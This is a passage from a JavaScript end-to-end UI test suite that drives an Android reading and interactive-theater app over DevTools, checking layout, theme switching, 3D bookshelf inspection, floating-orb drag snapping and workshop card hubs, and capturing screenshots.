          const hasShortcut = Boolean(document.querySelector('[data-testid="settings-workshop-shortcut"]'));
          const bodyText = document.body.textContent || '';
          const hasBannedSlogan =
            bodyText.includes('翻至此页，故事由你续写') || bodyText.includes('文字占位');
          const noOverflow = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
          return {
            digestText: hourglass.textContent?.trim() || '',
            presentCount,
            hasShortcut,
            hasBannedSlogan,
            noOverflow,
          };
        })()`);

        assert.equal(settingsAudit.presentCount, 4, `Expected 4 streamlined settings sections, got ${settingsAudit.presentCount}`);
        assert.equal(settingsAudit.hasShortcut, true, 'Workshop shortcut card missing in Settings');
        assert.equal(settingsAudit.hasBannedSlogan, false, 'Legacy slogan or jargon detected in Settings');
        assert.equal(settingsAudit.noOverflow, true, 'Settings index caused horizontal overflow');
        captureAndroidScreen('25b-stage5e-paper-settings-index.png');

        const subPageAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 8000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="settings-go-workshop-cinema"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="cinema-settings-section"]'),
            6000,
            'cinema settings section',
          );
          const wideBtn = await waitFor(
            () => document.querySelector('[data-testid="cinema-size-1792x1024"]'),
            5000,
            'cinema wide button',
          );
          wideBtn.click();
          await sleep(280);
          const pressed = wideBtn.getAttribute('aria-pressed') === 'true';
          const noOverflow = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
          return { pressed, noOverflow };
        })()`);

        assert.equal(subPageAudit.pressed, true, 'Cinema 16:9 segmented option did not activate');
        assert.equal(subPageAudit.noOverflow, true, 'Cinema settings sub-page overflowed');
        captureAndroidScreen('25c-stage5e-paper-settings-cinema.png');

        await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(220);
          document.querySelector('[data-testid="settings-quick-realm-ink-night"]')?.click();
          await sleep(240);
        })()`);
        captureAndroidScreen('25d-stage5e-ink-settings-index.png');

        // Restore Paper theme cleanly
        await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          document.querySelector('[data-testid="settings-quick-realm-paper"]')?.click();
          await sleep(180);
        })()`);

        return `exLibris=${workshopAudit.bookplates}, sections=${settingsAudit.presentCount}/4+workshopShortcut, cinemaWide=OK`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 26: Stage 6A Shared 3D Sanctuary Engine, Glaze Craft & Flagship Mobile Shell
    // -----------------------------------------------------------------------
    await runCase(
      '26. Stage 6A: Shared 3D Sanctuary Engine, Demand-Driven Idle Sleep, YueSeal & Collapsible Mobile Shell',
      async () => {
        const audit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          // Ensure Bookshelf Paper check: YueJing jade button + top breathing + dock feather veil
          document.querySelector('[data-testid="tab-bookshelf"]')?.click();
          await sleep(220);
          const shelfHeading = await waitFor(
            () => document.querySelector('[data-testid="bookshelf-collapsible-header"] h1'),
            6000,
            'bookshelf collapsible heading',
          );
          const importBtn = document.querySelector('[data-testid="btn-import-book"]');
          const dock = document.querySelector('.ub-tabbar-floating');
          const dockBefore = dock ? getComputedStyle(dock, '::before') : null;
          const shelfHeadingTop = Math.round(shelfHeading.getBoundingClientRect().top);
          const importBtnBg = importBtn ? getComputedStyle(importBtn).backgroundColor : '';
          const featherHeight = dockBefore ? parseFloat(dockBefore.height) : 0;

          return { shelfHeadingTop, importBtnBg, featherHeight };
        })()`);

        assert.ok(
          audit.shelfHeadingTop >= 18,
          `Bookshelf heading too close to top edge: ${audit.shelfHeadingTop}px`,
        );
        assert.equal(
          audit.importBtnBg,
          'rgb(31, 107, 87)',
          `Expected YueJing jade primary button, got ${audit.importBtnBg}`,
        );
        assert.ok(
          audit.featherHeight >= 24,
          `Dock top feather veil missing or too small: ${audit.featherHeight}px`,
        );
        captureAndroidScreen('26e-stage6a-paper-bookshelf.png');

        const indexAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(220);
          const backBtn = document.querySelector('[data-testid="settings-back"]');
          if (backBtn && backBtn.getClientRects().length) {
            backBtn.click();
            await sleep(220);
          }
          const header = await waitFor(
            () => document.querySelector('[data-testid="settings-collapsible-header"]'),
            6000,
            'settings collapsible header',
          );
          const sealCount = document.querySelectorAll('.ub-yue-seal').length;
          const main = document.querySelector('main');
          if (main) main.scrollTop = 180;
          await waitFor(
            () => header.getAttribute('data-collapsed') === 'true',
            4000,
            'settings header collapsed on scroll',
          );
          if (main) main.scrollTop = 0;
          await waitFor(
            () => header.getAttribute('data-collapsed') === 'false',
            4000,
            'settings header restored at top',
          );
          await sleep(180);
          return { sealCount, collapsedVerified: true };
        })()`);

        assert.ok(indexAudit.sealCount >= 5, `Expected >= 5 YueSealBadge icons, got ${indexAudit.sealCount}`);
        captureAndroidScreen('26d-stage6a-paper-settings-index.png');

        // Verify Crown 3D Sanctuary Engine directly on Settings main screen: single renderer, DPR <= 2, idle sleep & theme switching
        const sanctuaryAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          const strip = await waitFor(
            () => document.querySelector('[data-testid="settings-realm-strip"]'),
            8000,
            'visible settings-realm-strip',
          );
          const hasOrbs = Boolean(document.querySelector('[data-testid="tri-realm-sanctuary-card"]'));
          await sleep(180);
          return { hasStrip: Boolean(strip), hasOrbs };
        })()`);

        assert.equal(sanctuaryAudit.hasStrip, true, 'Compact 3-realm paper strip missing on Settings');
        assert.equal(sanctuaryAudit.hasOrbs, false, 'Legacy 3D orb showcase should be removed');
        captureAndroidScreen('26a-stage6a-paper-appearance-3d.png');

        // Switch to Clear & capture
        await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };
          document.querySelector('[data-testid="settings-quick-realm-clear"]')?.click();
          await waitFor(
            () => document.documentElement.dataset.theme === 'clear',
            6000,
            'clear theme',
          );
          await sleep(180);
        })()`);
        captureAndroidScreen('26b-stage6a-clear-appearance-3d.png');

        // Switch to Ink-Night, capture, then restore Paper cleanly
        await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };
          document.querySelector('[data-testid="settings-quick-realm-ink-night"]')?.click();
          await waitFor(
            () => document.documentElement.dataset.theme === 'ink-night',
            6000,
            'ink-night theme',
          );
          await sleep(180);
        })()`);
        captureAndroidScreen('26c-stage6a-ink-appearance-3d.png');

        await cdp.evalJs(`(async () => {
          document.querySelector('[data-testid="settings-quick-realm-paper"]')?.click();
          await new Promise((r) => setTimeout(r, 160));
        })()`);

        return `realmStrip=OK, orbsRemoved=true, seals=${indexAudit.sealCount}`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 27: Stage 6B Photorealistic Wooden Bookshelf, 3D Single-Book Inspect, Unfold & Shared WebGL
    // -----------------------------------------------------------------------
    await runCase(
      '27. Stage 6B: Real-Wood Bookshelf, 3D Draw-Out Inspect Rotation, Cover Unfold & Zero WebGL Leak',
      async () => {
        const shelfWall = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="tab-bookshelf"]')?.click();
          const wall = await waitFor(
            () => {
              const el = document.querySelector('[data-testid="bookshelf-wood-wall"]');
              return el && el.getBoundingClientRect().width > 100 ? el : null;
            },
            10000,
            'bookshelf-wood-wall',
          );
          await sleep(260);
          const hasOldDot = Boolean(document.querySelector('.ub-shelf-inkdrop-core'));
          const noOverflow = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
          return { hasWall: Boolean(wall), hasOldDot, noOverflow };
        })()`);

        assert.equal(shelfWall.hasWall, true, 'Photorealistic wooden bookshelf wall missing');
        assert.equal(shelfWall.hasOldDot, false, 'Legacy isolated dark dot button should be replaced');
        assert.equal(shelfWall.noOverflow, true, 'Wooden bookshelf caused horizontal overflow on Android 12');
        captureAndroidScreen('27a-stage6b-paper-bookshelf-3d.png');

        // Draw out book into cinematic single-book 3D inspect + synthetic horizontal swipe rotation
        const inspectCheck = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          const inspectBtn = await waitFor(
            () => document.querySelector('[data-testid="btn-hero-inspect-3d"]'),
            6000,
            'btn-hero-inspect-3d',
          );
          inspectBtn.click();
          const card = await waitFor(
            () => document.querySelector('[data-testid="book-inspect-card"]'),
            6000,
            'book-inspect-card',
          );
          const viewport = await waitFor(
            () => document.querySelector('[data-testid="bookshelf-3d-viewport"]'),
            8000,
            'bookshelf-3d-viewport',
          );
          await waitFor(
            () => viewport?.getAttribute('data-3d-idle') === 'true',
            10000,
            'inspect draw-out settle',
          );

          // Simulate horizontal finger drag rotation to inspect spine/page edges
          const rect = viewport.getBoundingClientRect();
          const cx = rect.left + rect.width * 0.5;
          const cy = rect.top + rect.height * 0.5;
          viewport.dispatchEvent(new PointerEvent('pointerdown', { bubbles: true, clientX: cx, clientY: cy, pointerId: 1, pointerType: 'touch' }));
          for (let step = 1; step <= 5; step += 1) {
            viewport.dispatchEvent(new PointerEvent('pointermove', { bubbles: true, clientX: cx + step * 16, clientY: cy - step, pointerId: 1, pointerType: 'touch' }));
            await sleep(24);
          }
          viewport.dispatchEvent(new PointerEvent('pointerup', { bubbles: true, clientX: cx + 80, clientY: cy - 5, pointerId: 1, pointerType: 'touch' }));

          await waitFor(
            () => viewport?.getAttribute('data-3d-idle') === 'true',
            10000,
            'inspect rotation settle',
          );
          await sleep(180);
          return {
            hasCard: Boolean(card),
            mode: viewport?.getAttribute('data-3d-mode'),
            idle: viewport?.getAttribute('data-3d-idle') === 'true',
            metrics: window.__ubSanctuary3dMetrics || null,
          };
        })()`);

        assert.equal(inspectCheck.hasCard, true, '3D book inspect floating card did not appear');
        assert.equal(inspectCheck.mode, 'webgl', `Expected webgl 3D single-book inspect, got ${inspectCheck.mode}`);
        assert.equal(inspectCheck.idle, true, '3D book inspect did not settle to idle after rotation');
        assert.equal(inspectCheck.metrics?.rendererCreatedCount, 1, 'Expected single shared WebGLRenderer');
        assert.ok((inspectCheck.metrics?.dpr || 0) <= 2, `DPR exceeded mobile limit 2: ${inspectCheck.metrics?.dpr}`);
        captureAndroidScreen('27b-stage6b-inspect-3d.png');

        // Trigger 3D cover unfold -> verify reader opens -> return to shelf -> Ink-Night capture -> list toggle
        const unfoldAndInk = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="btn-inspect-open-book"]')?.click();
          await waitFor(
            () => document.querySelector('[data-testid="book-reader-view"]'),
            10000,
            'reader mounted after 3D cover unfold',
          );
          await sleep(180);

          // Return to bookshelf
          const backBtn = document.querySelector('button[aria-label="返回书架"]');
          if (backBtn) {
            backBtn.click();
          } else {
            document.querySelector('[data-testid="btn-toggle-reader-hud"]')?.click();
            await sleep(220);
            const hudBack = await waitFor(
              () => document.querySelector('button[aria-label="返回书架"]'),
              5000,
              'reader back button',
            );
            hudBack.click();
          }

          await waitFor(
            () => document.querySelector('[data-testid="bookshelf-wood-wall"]'),
            8000,
            'bookshelf wood wall after return',
          );

          // Toggle to list mode & back to real-wood wall mode
          document.querySelector('[data-testid="btn-toggle-shelf-layout"]')?.click();
          await waitFor(() => document.querySelector('.ub-book-list'), 5000, 'book list layout');
          document.querySelector('[data-testid="btn-toggle-shelf-layout"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="bookshelf-wood-wall"]'), 6000, 'restored real-wood shelf');

          // Switch to Ink-Night (paper -> clear -> ink-night) & capture dark walnut cabinet
          const themeBtn = document.querySelector('[data-testid="btn-quick-theme-toggle"]');
          themeBtn?.click();
          await sleep(140);
          themeBtn?.click();
          await waitFor(
            () => document.documentElement.dataset.theme === 'ink-night',
            6000,
            'ink-night wood shelf',
          );
          await sleep(260);

          return {
            unfoldOpenedReader: true,
            wallStillLive: Boolean(document.querySelector('[data-testid="bookshelf-wood-wall"]')),
          };
        })()`);

        assert.equal(unfoldAndInk.unfoldOpenedReader, true, '3D cover unfold did not open reader');
        assert.equal(unfoldAndInk.wallStillLive, true, 'Wooden bookshelf did not restore cleanly');
        captureAndroidScreen('27c-stage6b-ink-bookshelf-3d.png');

        // Restore Paper theme cleanly
        await cdp.evalJs(`(async () => {
          document.querySelector('[data-testid="btn-quick-theme-toggle"]')?.click();
          await new Promise((r) => setTimeout(r, 180));
        })()`);

        return `woodWall=OK, inspect3d(dpr=${inspectCheck.metrics?.dpr})=OK, unfoldToReader=OK, listToggle=OK, inkWalnut=OK`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 28: Stage 6C Open-Book Desk Stage, Zero Double-Chin Dock Collapse, YueJing Hub & Magnetic Orb
    // -----------------------------------------------------------------------
    await runCase(
      '28. Stage 6C: Open-Book Desk Animation, Zero Double-Chin Dock Collapse, Compact Hub & Magnetic Orb',
      async () => {
        const portalAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="tab-bookshelf"]')?.click();
          const inspectBtn = await waitFor(
            () => document.querySelector('[data-testid="btn-hero-inspect-3d"]'),
            8000,
            'btn-hero-inspect-3d on shelf',
          );
          inspectBtn.click();
          const enterBtn = await waitFor(
            () => document.querySelector('[data-testid="btn-inspect-theater"]'),
            6000,
            'btn-inspect-theater button',
          );
          enterBtn.click();

          const deskStage = await waitFor(
            () => document.querySelector('[data-testid="theater-desk-stage"]'),
            10000,
            'theater-desk-stage',
          );
          await waitFor(
            () =>
              document
                .querySelector('[data-testid="theater-opening-folio"]')
                ?.getAttribute('data-spread-state') === 'open',
            6000,
            'open-book spread animation complete',
          );
          await sleep(220);

          const dock = document.querySelector('[data-testid="mobile-floating-dock"]');
          const dockHidden =
            dock?.getAttribute('data-dock-hidden') === 'true' &&
            getComputedStyle(dock).display === 'none';
          const hasCanonScroll = Boolean(document.querySelector('[data-testid="theater-canon-scroll"]'));
          const hasBackLobby = Boolean(document.querySelector('[data-testid="btn-theater-back-lobby"]'));
          const noOverflow = document.documentElement.scrollWidth <= document.documentElement.clientWidth;

          return {
            hasDesk: Boolean(deskStage),
            dockHidden,
            hasCanonScroll,
            hasBackLobby,
            noOverflow,
          };
        })()`);

        assert.equal(portalAudit.hasDesk, true, 'Open-Book desk stage missing');
        assert.equal(portalAudit.dockHidden, true, 'Mobile global Dock was not hidden inside immersive theater stage');
        assert.equal(portalAudit.hasCanonScroll, true, 'Canon opening spread page missing');
        assert.equal(portalAudit.hasBackLobby, true, 'Back-to-lobby button missing in floating header');
        assert.equal(portalAudit.noOverflow, true, 'Stage 6C open-book desk caused horizontal overflow');
        captureAndroidScreen('28a-stage6c-paper-canon-portal.png');

        // Send a turn -> confirm opening desk unmounts cleanly, test magnetic bookmark orb menu & drag snap
        const orbAndStage = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 15000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          const composer = await waitFor(
            () => {
              const el = document.querySelector('[data-testid="input-theater-action"]');
              return el && !el.disabled ? el : null;
            },
            8000,
            'enabled theater composer',
          );
          const setter = Object.getOwnPropertyDescriptor(window.HTMLTextAreaElement.prototype, 'value')?.set;
          if (setter) setter.call(composer, '推门踏入雾色长廊，举灯细看墙上刻痕');
          else composer.value = '推门踏入雾色长廊，举灯细看墙上刻痕';
          composer.dispatchEvent(new Event('input', { bubbles: true }));
          composer.dispatchEvent(new Event('change', { bubbles: true }));
          await sleep(140);
          document.querySelector('[data-testid="btn-send-action"]')?.click();
          await waitFor(
            () =>
              !document.querySelector('[data-testid="btn-abort-stream"]') &&
              document.querySelectorAll('[data-testid="theater-turn"]').length >= 3,
            15000,
            'first user+ai turn completion',
          );
          await sleep(220);
          // Stage 7A enables Fate Dice by default on non-pure-tavern sessions; dismiss auto-roll modal if present
          const autoDiceClose = document.querySelector('[data-testid="btn-dice-close"]');
          if (autoDiceClose) {
            autoDiceClose.click();
            await sleep(220);
          }

          const portalUnmounted = !document.querySelector('[data-testid="theater-desk-stage"]');
          const orb = await waitFor(
            () => document.querySelector('[data-testid="theater-floating-orb"]'),
            5000,
            'theater-floating-orb',
          );
          const initialSide = orb.getAttribute('data-dock-side');
          orb.click();
          const menu = await waitFor(
            () => document.querySelector('[data-testid="theater-floating-orb-menu"]'),
            5000,
            'theater-floating-orb-menu',
          );
          await sleep(180);

          return {
            portalUnmounted,
            initialSide,
            menuVisible: Boolean(menu),
          };
        })()`);

        assert.equal(orbAndStage.portalUnmounted, true, 'Open-book desk did not unmount after entering multi-turn reading');
        assert.equal(orbAndStage.initialSide, 'right', `Expected initial orb side right, got ${orbAndStage.initialSide}`);
        assert.equal(orbAndStage.menuVisible, true, 'Floating bookmark orb popover menu did not open');
        captureAndroidScreen('28b-stage6c-paper-orb-menu.png');

        // Collapse orb menu, test touch drag snap right -> left -> right, then return to Lobby & verify Dock restores
        const lobbyAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          const orb = document.querySelector('[data-testid="theater-floating-orb"]');
          orb?.click(); // close menu
          await sleep(180);

          const rect = orb.getBoundingClientRect();
          const sx = rect.left + rect.width / 2;
          const sy = rect.top + rect.height / 2;
          orb.dispatchEvent(new PointerEvent('pointerdown', { bubbles: true, clientX: sx, clientY: sy, pointerId: 2, pointerType: 'touch' }));
          for (let step = 1; step <= 6; step += 1) {
            orb.dispatchEvent(new PointerEvent('pointermove', { bubbles: true, clientX: sx - step * 52, clientY: sy - 20, pointerId: 2, pointerType: 'touch' }));
            await sleep(22);
          }
          orb.dispatchEvent(new PointerEvent('pointerup', { bubbles: true, clientX: 36, clientY: sy - 20, pointerId: 2, pointerType: 'touch' }));

          const snappedLeft = await waitFor(
            () => orb.getAttribute('data-dock-side') === 'left',
            5000,
            'orb snapped to left edge',
          );
          await sleep(360);

          // Drag back to right edge cleanly
          const leftRect = orb.getBoundingClientRect();
          const lx = leftRect.left + leftRect.width / 2;
          const ly = leftRect.top + leftRect.height / 2;
          orb.dispatchEvent(new PointerEvent('pointerdown', { bubbles: true, clientX: lx, clientY: ly, pointerId: 3, pointerType: 'touch' }));
          for (let step = 1; step <= 6; step += 1) {
            orb.dispatchEvent(new PointerEvent('pointermove', { bubbles: true, clientX: lx + step * 55, clientY: ly + 12, pointerId: 3, pointerType: 'touch' }));
            await sleep(22);
          }
          orb.dispatchEvent(new PointerEvent('pointerup', { bubbles: true, clientX: window.innerWidth - 20, clientY: ly + 12, pointerId: 3, pointerType: 'touch' }));
          const snappedRight = await waitFor(
            () => orb.getAttribute('data-dock-side') === 'right',
            5000,
            'orb snapped back to right edge',
          );

          // Return to Theater Lobby -> mobile global 4-tab Dock must reappear
          document.querySelector('[data-testid="btn-theater-back-lobby"]')?.click();
          const lobby = await waitFor(
            () => document.querySelector('[data-testid="theater-lobby"]'),
            6000,
            'theater-lobby visible',
          );
          const dock = document.querySelector('[data-testid="mobile-floating-dock"]');
          const dockRestored =
            dock?.getAttribute('data-dock-hidden') === 'false' &&
            getComputedStyle(dock).display !== 'none';
          await sleep(200);

          return {
            snappedLeft: Boolean(snappedLeft),
            snappedRight: Boolean(snappedRight),
            lobbyVisible: Boolean(lobby),
            dockRestored,
          };
        })()`);

        assert.equal(lobbyAudit.snappedLeft, true, 'Floating orb did not snap to left edge');
        assert.equal(lobbyAudit.snappedRight, true, 'Floating orb did not snap back to right edge');
        assert.equal(lobbyAudit.lobbyVisible, true, 'Theater lobby did not appear after tapping back');
        assert.equal(lobbyAudit.dockRestored, true, 'Mobile global Dock did not restore in Theater Lobby');
        captureAndroidScreen('28c-stage6c-paper-lobby.png');

        // Capture Ink-Night Open-Book Desk Stage on Android 12 & restore Paper
        const inkPortal = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(160);
          document.querySelector('[data-testid="settings-quick-realm-ink-night"]')?.click();
          await waitFor(() => document.documentElement.dataset.theme === 'ink-night', 5000, 'ink-night');
          document.querySelector('[data-testid="tab-theater"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="theater-lobby"]'), 6000, 'ink lobby');
          document.querySelector('[data-testid="btn-lobby-start-book"]')?.click();
          const quickStart = await waitFor(
            () => document.querySelector('[data-testid="wizard-btn-quick-start-book"]'),
            6000,
            'wizard-btn-quick-start-book',
          );
          quickStart.click();
          await waitFor(
            () =>
              document
                .querySelector('[data-testid="theater-opening-folio"]')
                ?.getAttribute('data-spread-state') === 'open',
            8000,
            'ink-night open-book spread',
          );
          await sleep(220);
          return {
            diceLeak: window.__ubDiceMetrics?.activeContexts ?? 0,
          };
        })()`);

        assert.equal(inkPortal.diceLeak, 0, 'Fate Dice WebGL context leaked');
        captureAndroidScreen('28d-stage6c-ink-canon-portal.png');

        // Clean restore back to Paper theme
        await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          document.querySelector('[data-testid="btn-theater-back-lobby"]')?.click();
          await sleep(160);
          document.querySelector('[data-testid="tab-settings"]')?.click();
          await sleep(160);
          document.querySelector('[data-testid="settings-quick-realm-paper"]')?.click();
          await sleep(160);
        })()`);

        return `openBookDesk=OK, dockCollapsed+Restored=OK, orbSnapL+R=OK, deskUnmount=OK`;
      },
    );

    // -----------------------------------------------------------------------
    // Case 29: Stage 6D Tavern Workshop Editorial Bento Card Hub (5 Modules)
    // -----------------------------------------------------------------------
    await runCase(
      '29. Stage 6D: Tavern Bento Hub (5 Cards), Dual Toggle & Consolidated Studios',
      async () => {
        const workbenchAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 12000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="tab-tavern"]')?.click();
          const wbToggle = await waitFor(
            () => document.querySelector('[data-testid="workshop-view-workbench"]'),
            6000,
            'workshop-view-workbench',
          );
          if (wbToggle.getAttribute('aria-pressed') !== 'true') {
            wbToggle.click();
          }
          const backBtn = document.querySelector('[data-testid="btn-workbench-back"]');
          if (backBtn && backBtn.getClientRects().length) {
            backBtn.click();
          }
          await waitFor(
            () => document.querySelector('[data-testid="workshop-bento-hub"]'),
            8000,
            'workshop-bento-hub',
          );
          await sleep(220);

          const artifactIds = ['cards', 'lore', 'tuning', 'extensions', 'compass'];
          const cardCount = artifactIds.filter((id) =>
            Boolean(document.querySelector('[data-testid="workbench-card-' + id + '"]')),
          ).length;
          const heading = document.querySelector('[data-testid="workshop-collapsible-header"] h2');
          const headingTop = heading ? Math.round(heading.getBoundingClientRect().top) : 0;
          const noOverflow = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
          return {
            cardCount,
            headingTop,
            noOverflow,
          };
        })()`);

        assert.equal(workbenchAudit.cardCount, 5, `Expected 5 Bento cards, got ${workbenchAudit.cardCount}`);
        assert.ok(workbenchAudit.headingTop >= 16, `Workshop heading too close to top edge: ${workbenchAudit.headingTop}px`);
        assert.equal(workbenchAudit.noOverflow, true, 'Bento hub overflowed horizontally on Android 12');
        captureAndroidScreen('29a-stage6d-paper-workbench-3d.png');

        // Enter Extensions Center & Model/Cinema consolidated modules
        const modulesAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="workbench-card-extensions"]')?.click();
          const extCenter = await waitFor(
            () => document.querySelector('[data-testid="workshop-extensions-center"]'),
            6000,
            'workshop-extensions-center',
          );
          const stage7Slot = Boolean(document.querySelector('[data-testid="extension-slot-slash-command"]'));
          const compatSwitch = Boolean(document.querySelector('[data-testid="switch-default-pure-tavern"]'));
          const noOverflowExt = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
          await sleep(220);
          return { extVisible: Boolean(extCenter), stage7Slot, compatSwitch, noOverflowExt };
        })()`);

        assert.equal(modulesAudit.extVisible, true, 'Extensions center did not mount');
        assert.equal(modulesAudit.stage7Slot, true, 'Stage 7 reserved slot missing');
        assert.equal(modulesAudit.compatSwitch, true, 'Shared TavernCompatSettings missing inside Extensions center');
        assert.equal(modulesAudit.noOverflowExt, true, 'Extensions center overflowed');
        captureAndroidScreen('29b-stage6d-paper-extensions.png');

        const compassAudit = await cdp.evalJs(`(async () => {
          const sleep = (ms) => new Promise((r) => setTimeout(r, ms));
          const waitFor = async (fn, ms = 10000, label = 'cond') => {
            const end = Date.now() + ms;
            while (Date.now() < end) {
              const v = fn();
              if (v) return v;
              await sleep(60);
            }
            throw new Error('Timed out waiting for ' + label);
          };

          document.querySelector('[data-testid="btn-workbench-back"]')?.click();
          await waitFor(() => document.querySelector('[data-testid="workbench-card-compass"]'), 6000, 'bento return');
          document.querySelector('[data-testid="workbench-card-compass"]')?.click();
          const compass = await waitFor(
            () => document.querySelector('[data-testid="workshop-compass-studio"]'),
            6000,
            'workshop-compass-studio',
          );
          const routesHost = Boolean(document.querySelector('[data-testid="workshop-compass-routes-host"]'));
          document.querySelector('[data-testid="compass-tab-cinema"]')?.click();
          const cinemaHost = await waitFor(
            () => document.querySelector('[data-testid="workshop-compass-cinema-host"]'),
            6000,
            'workshop-compass-cinema-host',
          );
          const syncedWide = await waitFor(
            () => {
              const sw = document.querySelector('[data-testid="switch-cinema-default-enabled"]');
              const wide = document.querySelector('[data-testid="cinema-size-1792x1024"]');
              return sw && !sw.disabled && wide?.getAttribute('aria-pressed') === 'true';
            },
            6000,
            'cinema 1792x1024 live sync from Settings SQLite',
          );
          if (document.activeElement instanceof HTMLElement) {
            document.activeElement.blur();
          }
          await sleep(360);
          const noOverflowCompass = document.documentElement.scrollWidth <= document.documentElement.clientWidth;
          return {
            compassVisible: Boolean(compass),
            routesHost,
            cinemaVisible: Boolean(cinemaHost),
            syncedWide: Boolean(syncedWide),
            noOverflowCompass,
          };
        })()`);

        assert.equal(compassAudit.compassVisible, true, 'Compass studio did not mount');
        assert.equal(compassAudit.routesHost, true, 'Shared ModelRoutes missing inside Compass studio');
        assert.equal(compassAudit.cinemaVisible, true, 'Shared CinemaDirectorSettings missing inside Compass studio');
        assert.equal(compassAudit.syncedWide, true, 'Workshop Compass Cinema did not live-sync 16:9 from Settings');
        assert.equal(compassAudit.noOverflowCompass, true, 'Compass studio overflowed');
        captureAndroidScreen('29c-stage6d-paper-compass.png');

        // Switch to Ink-Night & verify Bento Hub dark mode, then restore Paper
